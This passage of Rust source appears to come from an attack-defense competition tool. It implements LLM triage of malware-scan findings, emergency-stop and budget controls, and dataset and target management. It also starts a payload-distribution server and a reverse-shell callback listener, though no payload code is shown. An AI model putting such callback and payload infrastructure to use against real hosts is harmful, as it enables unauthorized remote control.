    #[allow(clippy::too_many_arguments)]
    fn judge_drain(
        &self,
        run: &mut ScanRun,
        profile: &Profile,
        rules: &MergedRules,
        prompt_text: &str,
        config: &EngineConfig,
        candidates: Vec<Candidate>,
        cancel: &AtomicBool,
    ) {
        let _guard = self.judge_mutex.lock();
        self.judge_drain_locked(run, profile, rules, prompt_text, config, candidates, cancel);
    }

    /// drain 本体（调用方必须已持 `judge_mutex`）。
    #[allow(clippy::too_many_arguments)]
    fn judge_drain_locked(
        &self,
        run: &mut ScanRun,
        profile: &Profile,
        rules: &MergedRules,
        prompt_text: &str,
        config: &EngineConfig,
        candidates: Vec<Candidate>,
        cancel: &AtomicBool,
    ) {
        // 在册复核（数据集手术 / TTL 老化两道防线）：np_start 重入线程的候选
        // 在 judge_mutex **之外**组装、TTL sweep 不取研判锁——组装早于手术、
        // 进段晚于手术的 drain 手里是旧数据集的候选，不拦则结论缓存/用量
        // 记账写进新树。不在册候选整条剔除（pending 终值按剔除后计）。
        let candidates: Vec<Candidate> = {
            let store = self.issues.lock();
            candidates
                .into_iter()
                .filter(|c| store.get(&c.issue_id).is_some())
                .collect()
        };
        let total = candidates.len() as u64;
        let fp = &rules.fingerprint;
        let pseg = profile_segment(profile);
        let vocab = rules.vocab.clone();
        // md5 分组（保持首现序；order 是工作队列——estop 重试会追加尾部）。
        let mut groups: BTreeMap<String, Vec<Candidate>> = BTreeMap::new();
        let mut order: VecDeque<String> = VecDeque::new();
        for c in candidates {
            if !groups.contains_key(&c.md5) {
                order.push_back(c.md5.clone());
            }
            groups.entry(c.md5.clone()).or_default().push(c);
        }
        while let Some(md5) = order.pop_front() {
            if cancel.load(Ordering::SeqCst) {
                break;
            }
            let Some(group) = groups.remove(&md5) else {
                continue;
            };
            // estop 停车（2s 轮询；取消可破）。停车计数按事件计（一次停车 +组员数），
            // 首次进停车态即刷 running 镜像（status 轮询实时可见）。
            let mut parked = false;
            while self.estop.load(Ordering::SeqCst) {
                if !parked {
                    parked = true;
                    run.stats.judge_estopped += group.len() as u64;
                    run.notes
                        .push("急停期间研判停车——release 后续跑".to_string());
                    self.mirror_running(run);
                }
                if cancel.load(Ordering::SeqCst) {
                    break;
                }
                std::thread::sleep(std::time::Duration::from_secs(2));
            }
            if parked {
                run.notes.push("急停 release——研判续跑".to_string());
            }
            if cancel.load(Ordering::SeqCst) {
                break;
            }
            // 预算熔断（日程 token 保险丝；0 = 不限）。
            if config.judge.daily_token_budget > 0 {
                let today = self.usage.lock().today_total();
                if today >= config.judge.daily_token_budget {
                    run.stats.judge_fused += group.len() as u64;
                    run.notes.push(format!(
                        "日程 token 预算熔断（今日 {today} ≥ 预算 {}）——剩余候选保持待研判",
                        config.judge.daily_token_budget
                    ));
                    continue;
                }
            }
            // 分层：强信号组机械直出（零 LLM）；混淆组走缓存/LLM。
            let (strongs, obfuscations): (Vec<&Candidate>, Vec<&Candidate>) =
                group.iter().partition(|c| c.layer == layer::STRONG);
            for c in &strongs {
                self.apply_strong_direct(run, c, fp);
            }
            if obfuscations.is_empty() {
                continue;
            }
            // 缓存查（组内所有混淆议题共享内容级结论）。
            let cached = {
                let cache = self.cache.lock();
                cache.get(&md5, fp).cloned()
            };
            if let Some(entry) = cached {
                run.stats.cache_hits += obfuscations.len() as u64;
                for c in &obfuscations {
                    let meta = JudgeMeta {
                        source: source_kind::CACHE.to_string(),
                        model: entry.meta.model.clone(),
                        elapsed_ms: entry.meta.elapsed_ms,
                        cache_hit: true,
                        input_tokens: 0,
                        output_tokens: 0,
                        rules_fp: fp.to_string(),
                        at_ms: now_ms(),
                        raw: None,
                    };
                    self.apply_conclusion(run, c, entry.core.clone(), meta);
                }
                self.mirror_running(run);
                continue;
            }
            // LLM 研判（组内首个候选组装提示词——同 md5 同内容）。
            let first = obfuscations[0];
            let req = serde_json::json!({
                "lane": "judge",
                "messages": [{
                    "role": "user",
                    "content": judge::build_prompt(
                        prompt_text,
                        &pseg,
                        &vocab,
                        &first.rel,
                        &format!("规则 {}（{}层）", first.rule_id, first.layer),
                        &prompt_excerpt(&first.excerpt, first.excerpt_truncated),
                        &self.render_target_context(),
                    )
                }],
                "max_tokens": config.judge.max_tokens,
                "timeout_ms": config.judge.timeout_ms,
            })
            .to_string();
            self.llm_calls.fetch_add(1, Ordering::SeqCst);
            let started = std::time::Instant::now();
            match judge::host_llm_complete(self.host, "gouchen", &req) {
                Ok(reply) => {
                    // 用量记账（写透——熔断决策依赖账面即时性）。
                    if let Err(e) = self
                        .usage
                        .lock()
                        .add(reply.input_tokens, reply.output_tokens)
                    {
                        run.notes.push(format!("用量记账失败: {e}"));
                    }
                    let (fields, parse_failed) = judge::parse_conclusion(
                        &reply.content,
                        &first.issue_id,
                        &first.rel,
                        &vocab,
                        if first.suggestion.is_empty() {
                            vocab.first().map(String::as_str).unwrap_or("ignore")
                        } else {
                            &first.suggestion
                        },
                        config.judge.evidence_snippet_cap,
                    );
                    let meta = JudgeMeta {
                        source: source_kind::LLM.to_string(),
                        model: reply.model.clone(),
                        elapsed_ms: started.elapsed().as_millis() as u64,
                        cache_hit: false,
                        input_tokens: reply.input_tokens,
                        output_tokens: reply.output_tokens,
                        rules_fp: fp.to_string(),
                        at_ms: now_ms(),
                        raw: if parse_failed {
                            Some(reply.content.clone())
                        } else {
                            None
                        },
                    };
                    // 缓存条目（内容级——core 是共享产物；meta 存生成调用侧账）。
                    let entry = CacheEntry {
                        rules_fp: fp.to_string(),
                        core: fields.core.clone(),
                        meta: meta.clone(),
                    };
                    if let Err(e) = self.cache.lock().put(&md5, entry) {
                        run.notes.push(format!("缓存写盘失败: {e}"));
                    }
                    run.stats.judged += obfuscations.len() as u64;
                    for c in &obfuscations {
                        let mut core = fields.core.clone();
                        // location 前缀改写：模型看到的是首题路径——同组其余
                        // 议题把自己的路径替换进去（保留 ":行号" 尾段）。
                        if core.location.starts_with(&first.rel) {
                            core.location =
                                format!("{}{}", c.rel, &core.location[first.rel.len()..]);
                        }
                        self.apply_conclusion(run, c, core, meta.clone());
                    }
                    self.mirror_running(run);
                }
                Err(JudgeFail::Estop) => {
                    // 宿主侧急停闸拒绝（-5）——停车等 release，然后重试同组。
                    run.stats.judge_estopped += group.len() as u64;
                    run.notes
                        .push("宿主急停闸拒绝研判（-5）——停车等待 release".to_string());
                    while self.estop.load(Ordering::SeqCst) && !cancel.load(Ordering::SeqCst) {
                        std::thread::sleep(std::time::Duration::from_secs(2));
                    }
                    if !cancel.load(Ordering::SeqCst) {
                        order.push_back(md5); // 回队重试
                    }
                }
                Err(JudgeFail::ModelFailed(detail)) => {
                    run.stats.judge_failed += group.len() as u64;
                    run.notes.push(format!(
                        "模型调用失败（{} 个候选保持待研判）: {detail}",
                        group.len()
                    ));
                    self.mirror_running(run);
                }
                Err(JudgeFail::NotWired) => {
                    // NotWired 即刻 break——整个 drain 只会触发一次，无旗标必要。
                    run.notes
                        .push("宿主 llm_complete 未接线——研判诚实停（候选保持待研判）".to_string());
                    break; // 继续调只有徒劳
                }
                Err(JudgeFail::Invalid(detail)) => {
                    run.stats.judge_failed += group.len() as u64;
                    run.notes
                        .push(format!("研判请求被拒（组装缺陷）: {detail}"));
                    self.mirror_running(run);
                }
            }
        }
        // 诚实 pending 终值：总候选 − 已结论（直出/LLM/缓存三种结论形态）。
        let concluded = run.stats.direct_rule + run.stats.judged + run.stats.cache_hits;
        run.stats.judge_pending = total.saturating_sub(concluded);
        self.mirror_running(run);
    }

    /// 强信号直出落盘（机械结论 + 议题状态转移 analyzed）。
    fn apply_strong_direct(&self, run: &mut ScanRun, c: &Candidate, fp: &str) {
        let (fields, meta) = judge::strong_direct(
            &c.issue_id,
            &c.rel,
            &c.rule_id,
            c.evidence.clone(),
            if c.suggestion.is_empty() {
                "ignore"
            } else {
                &c.suggestion
            },
            fp,
            now_ms(),
        );
        self.apply_conclusion(run, c, fields.core, meta);
        run.stats.direct_rule += 1;
    }

    /// 结论落盘：analysis 追加 + 议题状态转移（仅 pending → analyzed——
    /// 操作员的 whitelisted 终态不被扫描研判推翻）。**新近确认恶意**时发
    /// judge.confirmed 关键事件（见 `previously_confirmed`——重扫直出/
    /// 缓存复用/同判重研判不重发，重扫噪音闸）。
    fn apply_conclusion(
        &self,
        run: &mut ScanRun,
        c: &Candidate,
        core: CoreFields,
        meta: JudgeMeta,
    ) {
        let issue = {
            let store = self.issues.lock();
            match store.get(&c.issue_id) {
                Some(i) => i.clone(),
                None => {
                    run.notes
                        .push(format!("议题 {} 缺失（内存不一致）", c.issue_id));
                    return;
                }
            }
        };
        // 事件锚（须在 analysis 追加**之前**算——追加后本条即成「最近
        // 结论」；core/meta 随后进构造，先取走来源）：本次 malicious 且
        // 此前最近一次在史结论不是 malicious。覆盖首次结论 / 重研判翻判 /
        // 漏报改判三条路径。
        let newly_confirmed =
            core.verdict == verdict::MALICIOUS && !self.previously_confirmed(&c.issue_id);
        let event_source = meta.source.clone();
        let rec = AnalysisRecord {
            fields: NineFields {
                issue_id: c.issue_id.clone(),
                core,
            },
            meta,
        };
        if let Err(e) = self.analyses.append(&issue, rec) {
            run.notes.push(format!("研判落盘失败 {}: {e}", c.issue_id));
            return;
        }
        if newly_confirmed {
            // D2 关键事件外溢（best-effort——写盘失败注记不炸主流程；
            // 台账/工具结果才是权威面，事件面只做实时通知）。
            self.key_event(
                crate::model::event_type::JUDGE_CONFIRMED,
                Some(&issue.target_id),
                serde_json::json!({
                    "issue_id": c.issue_id,
                    "path": c.rel,
                    "rule_id": c.rule_id,
                    "verdict": verdict::MALICIOUS,
                    "source": event_source,
                }),
            );
        }
        if issue.status == issue_status::PENDING {
            let mut issue = issue;
            issue.status = issue_status::ANALYZED.to_string();
            issue.updated_ms = now_ms();
            let mut store = self.issues.lock();
            // 在册复核：结论落盘与状态回写之间议题可能已出册（TTL sweep）
            // 或数据集已换代——replace 是插入语义，不复核会把已出册议题
            // 回写成幽灵（结论留史，状态不回写）。
            if store.get(&c.issue_id).is_some() {
                if let Err(e) = store.replace(issue) {
                    run.notes
                        .push(format!("议题状态写盘失败 {}: {e}", c.issue_id));
                }
            } else {
                run.notes.push(format!(
                    "议题 {} 研判期间已出册——结论留史，状态不回写",
                    c.issue_id
                ));
            }
        }
    }

    /// 议题最近一次在史结论是否已是 malicious（judge.confirmed 去重锚——
    /// 与议题状态无关：漏报改判作用于已 analyzed 议题，重研判翻判作用于
    /// 已结论议题）。研判史缺席/不可读 = false（宁可多通知一次，不漏报）。
    fn previously_confirmed(&self, issue_id: &str) -> bool {
        self.analyses
            .latest(issue_id)
            .ok()
            .flatten()
            .is_some_and(|r| r.fields.core.verdict == verdict::MALICIOUS)
    }

    // -----------------------------------------------------------------------
    // np_start 重入（装载 sweep + 待研判续跑）
    // -----------------------------------------------------------------------

    /// np_start 钩子（幂等）：运行记录 sweep 补记中断 + pending 议题重入
    /// 研判（重启重入语义——批次 C）+ 调度器线程起臂。spawn 后台线程，
    /// 立即返回。
    pub fn on_start(self: &Arc<Self>) {
        if self.start_guard.set(()).is_err() {
            return; // 已跑过
        }
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-start-requeue".to_string())
            .spawn(move || {
                engine.requeue_worker();
            });
        if let Err(e) = spawned {
            self.startup_notes
                .lock()
                .push(format!("重入线程启动失败: {e}"));
        }
        // 调度器线程（批次 C——std 线程 tick 1s，与扫描线程族同形态；无
        // tokio 维持）。装载即扫描 schedules 重臂：首次见到 interval 调度
        // 记锚点，轮次锚定按档案锚点算当前轮。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-sched".to_string())
            .spawn(move || {
                loop {
                    let ms = engine.sched_tick_ms.load(Ordering::SeqCst).max(50);
                    std::thread::sleep(std::time::Duration::from_millis(ms));
                    engine.sched_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "调度器线程启动失败（调度停摆——工具面 schedule_list 可见）: {e}"
            ));
        }
        // 载荷分发服务线程（批次 D——supervisor 轮询：欲态 = 盘上
        // payload_server.json enabled 且非急停；bind/unbind + accept 泵。
        // 重启恢复上次启停态——enabled=true 开机即接管监听）。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-payload".to_string())
            .spawn(move || {
                loop {
                    let ms = engine.payload_tick_ms.load(Ordering::SeqCst).max(50);
                    std::thread::sleep(std::time::Duration::from_millis(ms));
                    engine.payload_server_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "载荷分发服务线程启动失败（分发出闸不可用——payload_serve 重登后自愈）: {e}"
            ));
        }
        // 回连监听 supervisor 线程（反弹执行件回连的接受面：欲态 = 盘上
        // cshell.json enabled 且非急停；bind/unbind + accept 泵 + 死会话
        // 清扫。重启恢复上次启停态；线程缺席时工具臂 cs_listen 同步补一次
        // tick——监听面不至于停摆）。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-cshell".to_string())
            .spawn(move || {
                loop {
                    let ms = engine.cs_tick_ms.load(Ordering::SeqCst).max(50);
                    std::thread::sleep(std::time::Duration::from_millis(ms));
                    engine.cs_server_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "回连监听线程启动失败（工具臂 cs_listen/cs_launch 同步补 tick 自愈）: {e}"
            ));
        }
        // 文件监控巡逻线程（批次四 A——线程常驻轮询 watch.json 欲态，
        // enabled 且到期才跑 quiet 扫描；estop 冻结周期跳过；重启恢复）。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-defmon".to_string())
            .spawn(move || {
                loop {
                    let ms = engine.defmon_tick_ms.load(Ordering::SeqCst).max(200);
                    std::thread::sleep(std::time::Duration::from_millis(ms));
                    engine.defmon_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "监控巡逻线程启动失败（自动巡逻不可用——mon_watch 重新启用后自愈）: {e}"
            ));
        }
        // 日志监听线程（批次四 B——线程常驻轮询 logtail.json 欲态，
        // tail-only 收割；estop 静默跳过；重启恢复）。同线程捎带挂起到期
        // sweep（批次四 D——1s 节奏足够维护模式自动恢复）与哨兵自愈
        // sweep（批次四 E——在册哨兵文件缺失重下发，不另开线程）。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-logtail".to_string())
            .spawn(move || {
                loop {
                    std::thread::sleep(std::time::Duration::from_millis(1000));
                    engine.disp_sweep();
                    engine.asset_sweep();
                    engine.logtail_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "日志监听线程启动失败（日志收割不可用——log_listen 重新启用后自愈）: {e}"
            ));
        }
        // 流量 tap 线程（批次四 B——线程常驻轮询 tap.json 欲态，本机 TCP
        // 转发 + 摘要旁路记录；estop 停听（监听摘除）；重启恢复）。
        let engine = Arc::clone(self);
        let spawned = std::thread::Builder::new()
            .name("gouchen-tap".to_string())
            .spawn(move || {
                loop {
                    std::thread::sleep(std::time::Duration::from_millis(250));
                    engine.tap_tick();
                }
            });
        if let Err(e) = spawned {
            self.startup_notes.lock().push(format!(
                "流量 tap 线程启动失败（tap 转发不可用——tap_listen 重新启用后自愈）: {e}"
            ));
        }
    }

    fn requeue_worker(self: &Arc<Self>) {
        // 0) TTL 老化 sweep（np_start 锚点之一——best-effort 失败注记继续）。
        if let Err(e) = self.sweep_ttl() {
            self.startup_notes
                .lock()
                .push(format!("启动 TTL 老化失败（留册下轮重试）: {e}"));
        }
        // 1) 运行记录 sweep（残留 running → interrupted）。
        match self.scans.sweep_interrupted() {
            Ok(n) if n > 0 => self
                .startup_notes
                .lock()
                .push(format!("装载 sweep：补记 {n} 条中断扫描")),
            Ok(_) => {}
            Err(e) => self
                .startup_notes
                .lock()
                .push(format!("装载 sweep 失败: {e}")),
        }
        // 2) 待研判议题重入（赛后不重入——调度自动停：议题保持待研判，
        //    读面照常；重新开赛后的下次启动续跑）。
        if let Err(e) = self.ensure_match_live() {
            self.startup_notes
                .lock()
                .push(format!("重入研判不启动（{e}）——待研判议题保持原状"));
            return;
        }
        let pending: Vec<Issue> = {
            let store = self.issues.lock();
            store
                .all()
                .into_iter()
                .filter(|i| i.status == issue_status::PENDING)
                .cloned()
                .collect()
        };
        if pending.is_empty() {
            return;
        }
        // 装配研判语境：档案/规则/提示词从最近扫描记录解析（judge_context
        // 抽取——issue_rejudge 臂同源复用）。
        let (profile, rules, prompt, config, root) = match self.judge_context() {
            Ok(x) => x,
            Err(e) => {
                self.startup_notes
                    .lock()
                    .push(format!("重入研判装配失败（议题保持待研判）: {e}"));
                return;
            }
        };
        let estop = Arc::clone(&self.estop);
        let mut candidates = Vec::new();
        let mut skipped = 0u64;
        for issue in pending {
            if estop.load(Ordering::SeqCst) {
                // 急停中不重入——保持待研判（release 后由下次扫描或
                // issue_rejudge 承载续跑；此处诚实注记）。
                skipped += 1;
                continue;
            }
            let abs = issue_abs_path(&root, &issue.path);
            let Ok(bytes) = std::fs::read(&abs) else {
                skipped += 1;
                continue;
            };
            let md5 = crate::model::md5_hex(&bytes);
            if md5 != issue.content_md5 {
                skipped += 1; // 内容已变——下轮扫描会以新指纹重立议题
                continue;
            }
            let content = String::from_utf8_lossy(&bytes).into_owned();
            candidates.push(candidate_from_issue(&issue, &rules, &config, &content, md5));
        }
        if skipped > 0 {
            self.startup_notes.lock().push(format!(
                "重入研判跳过 {skipped} 个不可读/内容已变/急停中的议题（保持待研判）"
            ));
        }
        if candidates.is_empty() {
            return;
        }
        // 借一条内存态运行记录承载统计（scan_id="requeue"——不落盘不入 running 闸）。
        let mut run = ScanRun::new(&profile.profile_id, &root);
        run.scan_id = "requeue".to_string();
        run.status = scan_status::RUNNING.to_string();
        let cancel = Arc::new(AtomicBool::new(false));
        self.judge_drain(
            &mut run, &profile, &rules, &prompt, &config, candidates, &cancel,
        );
        {
            let mut notes = self.startup_notes.lock();
            for n in &run.notes {
                notes.push(format!("重入研判: {n}"));
            }
            notes.push(format!(
                "重入研判完成: 直出 {} / LLM {} / 缓存 {} / 失败 {} / 待研判 {}",
                run.stats.direct_rule,
                run.stats.judged,
                run.stats.cache_hits,
                run.stats.judge_failed,
                run.stats.judge_pending
            ));
        }
    }

    // -----------------------------------------------------------------------
    // 数据集与目标上下文（批次二——赛后闸 / 目标生命周期 / TTL 老化 / 事件面）
    // -----------------------------------------------------------------------

    /// D2 关键事件单点漏斗（best-effort：写盘失败注记不炸主流程——台账/
    /// 工具结果才是权威面，事件文件只做实时通知；未接线不产生假路径写）。
    fn key_event(&self, type_: &str, target_id: Option<&str>, payload: serde_json::Value) {
        if self.data_dir.is_none() {
            return;
        }
        if let Err(e) = self.events.append(type_, target_id, payload) {
            self.startup_notes
                .lock()
                .push(format!("关键事件写盘失败（{type_}）: {e}"));
        }
    }

    /// 赛后边界闸（调度类动作——「机器替操作员干活」的变更）：state=archived
    /// 或 now > match_end_ms 诚实拒。罩 scan_start / issue_rejudge（烧 token
    /// 的研判调度）/ target_add·disable·enable·remove（目标面变更）。
    ///
    /// **不罩**：读面（status/list/get/target_list/dataset_status）；
    /// `issue_feedback`（操作员手工标注——赛后复盘标误报是设计内场景：
    /// 零调度零 token，规则增量进配置目录随下一场生效）；`target_select`
    /// （读面上下文）；`scan_cancel`（停车与边界同向）；dataset_init/
    /// archive/clear（数据集管理动作本身，是离开赛后态的唯一门——锁死的
    /// 管理面 = 永久死锁，语义不可行；归档/清场按定义就是赛后动作）。
    fn ensure_match_live(&self) -> Result<(), String> {
        let d = self.dataset.lock().get().clone();
        if d.state == dataset_state::ARCHIVED {
            return Err("赛后——数据集已归档（调度自动停；重新开赛走 dataset_init）".to_string());
        }
        if let Some(end) = d.match_end_ms
            && now_ms() > end
        {
            return Err(format!(
                "赛后——比赛结束边界已过（match_end_ms={end}）——调度自动停（重新开赛走 dataset_init）"
            ));
        }
        Ok(())
    }

    /// 数据集手术闸：**占住扫描互斥闸**（挡住并发 start_scan——否则扫描
    /// 记录/议题会落进刚换代的树）+ **等在途研判段让出**（judge_mutex——
    /// 重入线程/重研判的 drain 不得跨手术写盘，否则旧数据集议题被
    /// apply_conclusion 回写进新树）。有扫描进行中诚实拒。返回占位句柄，
    /// drop 即还闸（失败路径不漏闸）。锁序恒「扫描闸 → judge_mutex」，
    /// 与 scan worker（先占闸后进 drain）同序，无死锁环。
    fn begin_surgery(&self) -> Result<SurgeryGuard<'_>, String> {
        if self.scanning.swap(true, Ordering::SeqCst) {
            return Err("有扫描进行中——先 scan_cancel 或等完成再动数据集".to_string());
        }
        Ok(SurgeryGuard {
            scanning: &self.scanning,
            _judge: self.judge_mutex.lock(),
        })
    }

    /// attack 树整体归档移动（D5：rename 原子，失败 loud 不半移）。返回
    /// 归档槽位 stamp（树缺席或**处女树** = None——不视作失败）。槽位名 =
    /// 起始 unix 毫秒；同毫秒已有槽位则顺延（名字保序唯一——连续两次开赛
    /// 不撞槽）。处女树（ensure 建的空目录骨架——首装尚未产生任何赛季
    /// 数据）不占归档代：空归档只会吃掉一代保留额度、污染归档区。
    fn archive_current_tree(&self, p: &StorePaths) -> Result<Option<u64>, String> {
        if !p.attack_dir.exists() || !tree_has_files(&p.attack_dir) {
            return Ok(None);
        }
        let archives = p.archives_dir();
        std::fs::create_dir_all(&archives).map_err(|e| format!("归档目录创建失败: {e}"))?;
        let stamp = next_archive_slot(&archives, now_ms());
        let dst = archives.join(stamp.to_string());
        fs_retry(|| std::fs::rename(&p.attack_dir, &dst)).map_err(|e| {
            format!("数据集树归档移动失败（原树保持原位不半移——常见因：文件被占用）: {e}")
        })?;
        Ok(Some(stamp))
    }

    /// 归档副本自描述（best-effort）：开赛初始化直接自 live/idle 态搬走的
    /// 旧树，其 dataset.json 仍标 live/idle（或首装期从未落盘）——归档区的
    /// 副本必须自带 archived 标记，否则离线翻档会被误导成「进行中的赛季」
    /// （显式 dataset_archive 过的副本已带标记，不动）。刻意在**移动之后**
    /// 才补写：移动前预标会让一次 rename 失败的 init 留下「树还在原位却
    /// 已被标死」的工作树。失败只注记，不影响开赛。
    fn mark_archive_copy(&self, p: &StorePaths, stamp: u64) {
        let slot = p.archives_dir().join(stamp.to_string());
        let (mut ds, _) = DatasetStore::load(&slot.join("dataset.json"));
        let prev = ds.get().state.clone();
        if prev == dataset_state::ARCHIVED {
            return;
        }
        let res = ds.update(|d| {
            d.state = dataset_state::ARCHIVED.to_string();
            d.record(
                "archive",
                &format!("开赛初始化时整体归档（原态 {prev}——未显式 dataset_archive）"),
            );
        });
        if let Err(e) = res {
            self.startup_notes.lock().push(format!(
                "归档副本 archived 标记补写失败（archives/{stamp}）: {e}"
            ));
        }
    }

    /// 数据集手术后的重建落点：**全部**内存权威副本按新树重装载（议题库
    /// 空态 / 目标种子 / 数据集默认 idle / 缓存与用量空账 / 事件从头计数，
    /// 当前目标复位本机）。ScanStore/AnalysisStore 无状态（路径派生）不需
    /// 重载。议题库是状态副本（幂等索引 + 内存册）——不重载则旧数据集议题
    /// 留在内存，下一次 upsert/replace 会把它们回写进新树。
    fn rebuild_fresh_stores(&self, p: &StorePaths) {
        let issues = IssueStore::load(&p.issues_dir());
        let issue_notes = issue_load_notes(&issues);
        let (c, cn) = CacheStore::load(&p.cache_file());
        let (u, un) = UsageStore::load(&p.usage_file());
        let (t, tn) = TargetStore::load(&p.targets_file());
        let (ds, dn) = DatasetStore::load(&p.dataset_file());
        *self.issues.lock() = issues;
        *self.cache.lock() = c;
        *self.usage.lock() = u;
        *self.targets.lock() = t;
        *self.dataset.lock() = ds;
        self.events.reload();
        *self.current_target.lock() = LOCAL_TARGET_ID.to_string();
        let mut notes = self.startup_notes.lock();
        notes.extend(issue_notes);
        notes.extend(cn);
        notes.extend(un);
        notes.extend(tn);
        notes.extend(dn);
    }

    // -- 目标上下文 ----------------------------------------------------------

    /// 目标清单投影（花名册 + 当前目标标记；removed 软删不入列）。
    pub fn target_list(&self) -> serde_json::Value {
        let targets = self.targets.lock();
        let current = self.current_target.lock().clone();
        let items: Vec<serde_json::Value> = targets
            .roster()
            .iter()
            .map(|t| {
                let mut v = serde_json::to_value(t).unwrap_or_default();
                v["is_current"] = serde_json::Value::Bool(t.target_id == current);
                v
            })
            .collect();
        serde_json::json!({ "targets": items, "current_target": current })
    }

    /// 当前目标上下文（顶栏徽标/数据过滤锚点）。
    pub fn current_target(&self) -> String {
        self.current_target.lock().clone()
    }

    /// 接入目标（赛后闸罩目标变更——调度面纪律；direction 恒 web）。
    pub fn target_add(&self, name: &str, host: &str) -> Result<Target, String> {
        self.ensure_match_live()?;
        self.targets.lock().add(name, host)
    }

    /// 禁用目标（停调度语义——本机目标不可禁用）。
    pub fn target_disable(&self, target_id: &str) -> Result<Target, String> {
        self.ensure_match_live()?;
        if target_id == LOCAL_TARGET_ID {
            return Err("本机目标是扫描锚点，不可禁用".to_string());
        }
        self.targets
            .lock()
            .set_status(target_id, target_status::DISABLED)
    }

    /// 启用目标（禁用的逆转移——幂等）。removed 是终态不可启用（留档身份
    /// 不复活——重新接入走 target_add）；赛后闸同 disable/remove。
    pub fn target_enable(&self, target_id: &str) -> Result<Target, String> {
        self.ensure_match_live()?;
        let mut targets = self.targets.lock();
        match targets.by_id(target_id) {
            None => return Err(format!("目标不存在: {target_id}")),
            Some(t) if t.status == target_status::REMOVED => {
                return Err(format!(
                    "目标已移除，不可启用: {target_id}（移除是终态——重新接入走 target_add）"
                ));
            }
            _ => {}
        }
        targets.set_status(target_id, target_status::ACTIVE)
    }

    /// 移除目标（软删留档——removed 不入花名册；本机目标不可移除；当前
    /// 目标被移除时复位本机）。
    pub fn target_remove(&self, target_id: &str) -> Result<Target, String> {
        self.ensure_match_live()?;
        if target_id == LOCAL_TARGET_ID {
            return Err("本机目标是扫描锚点，不可移除".to_string());
        }
        let t = self
            .targets
            .lock()
            .set_status(target_id, target_status::REMOVED)?;
        let mut cur = self.current_target.lock();
        if *cur == target_id {
            *cur = LOCAL_TARGET_ID.to_string();
        }
        Ok(t)
    }

    /// 选定当前目标（读面上下文——无赛后闸；removed 拒）。
    pub fn target_select(&self, target_id: &str) -> Result<String, String> {
        {
            let targets = self.targets.lock();
            let t = targets
                .by_id(target_id)
                .ok_or_else(|| format!("目标不存在: {target_id}"))?;
            if t.status == target_status::REMOVED {
                return Err(format!("目标已移除，不可选定: {target_id}"));
            }
        }
        *self.current_target.lock() = target_id.to_string();
        Ok(target_id.to_string())
    }

    // -- 数据集生命周期 -------------------------------------------------------

    /// 数据集状态投影（dataset_status 臂 + status engine 块）。match_over =
    /// 边界已过但 state 仍 live 的诚实提示（调度闸按 ensure_match_live 的
    /// 复合条件走——两态都拒）。
    pub fn dataset_status(&self) -> serde_json::Value {
        let d = self.dataset.lock().get().clone();
        let mut v = serde_json::to_value(&d).unwrap_or_default();
        let match_over = d.match_end_ms.map(|e| now_ms() > e).unwrap_or(false);
        v["match_over"] = serde_json::Value::Bool(match_over);
        v
    }

    /// 开赛初始化（任意态 → live）：归档现树 → 重建空树 → 重新种子。
    /// keep_archives 跨赛季操作员偏好随身携带；归档失败 loud 不半移。
    pub fn dataset_init(
        &self,
        label: Option<&str>,
        end_ms: Option<u64>,
    ) -> Result<serde_json::Value, String> {
        // 入参先验（任何副作用之前——非法入参不占手术闸不动树）：标签去
        // 首尾空白、空 = 未命名、≤64 字符（标签进归档史与 UI 展示，长文本是
        // 噪音面）；结束边界必须是正整数毫秒（0 = 开赛即赛后，是误传不是
        // 意图——诚实拒而不是静默接受一个全闸关死的新赛季）。
        let label = match label {
            Some(l) => {
                let l = l.trim();
                if l.is_empty() {
                    None
                } else if l.chars().count() > 64 {
                    return Err(format!(
                        "赛季标签必须 ≤64 字符（现 {} 字符）",
                        l.chars().count()
                    ));
                } else {
                    Some(l.to_string())
                }
            }
            None => None,
        };
        if end_ms == Some(0) {
            return Err(
                "结束边界 end_ms 必须是正整数毫秒（0 等于开赛即赛后——未设边界请不传）".to_string(),
            );
        }
        // 手术闸：占扫描闸（挡并发 start_scan）+ 持研判互斥锁到函数尾
        // （在途 drain 不得跨手术写盘）。
        let p = self.require_data_dir()?;
        let _surgery = self.begin_surgery()?;
        let keep = self.dataset.lock().get().keep_archives;
        let stamp = self.archive_current_tree(&p)?;
        if let Some(s) = stamp {
            self.mark_archive_copy(&p, s);
        }
        p.ensure().map_err(|e| {
            format!(
                "新数据集目录重建失败（旧树已归档于 archives/{stamp}，内存仍是旧数据集——排除磁盘故障后重试 dataset_init）: {e}",
                stamp = stamp.unwrap_or(0)
            )
        })?;
        self.rebuild_fresh_stores(&p);
        // 新数据集：live + 携带 keep_archives + 开赛史。
        let mut d = Dataset::fresh(dataset_state::LIVE);
        d.keep_archives = keep;
        d.season_label = label.map(|s| s.to_string());
        d.match_end_ms = end_ms;
        d.record(
            "init",
            &match stamp {
                Some(s) => format!("旧数据集归档于 archives/{s}"),
                None => "首装无旧数据集".to_string(),
            },
        );
        self.dataset.lock().replace(d)?;
        Ok(self.dataset_status())
    }

    /// 赛后归档（仅 live → archived）：置态 + 史注记（树保持原位——读面
    /// 照常，D5；旧树在下一次 dataset_init 时整体移入归档区，归档副本
    /// 自带 archived 标记）。调度闸自此全关。
    pub fn dataset_archive(&self) -> Result<serde_json::Value, String> {
        let _p = self.require_data_dir()?;
        // 手术闸（计划 §九：无打开扫描时才允许 init/archive）。
        let _surgery = self.begin_surgery()?;
        {
            let d = self.dataset.lock().get().clone();
            if d.state != dataset_state::LIVE {
                return Err(format!(
                    "仅 live 态可归档（当前 {}）——归档是赛后动作，重新开赛走 dataset_init",
                    d.state
                ));
            }
        }
        let label_note = {
            let d = self.dataset.lock().get().clone();
            format!(
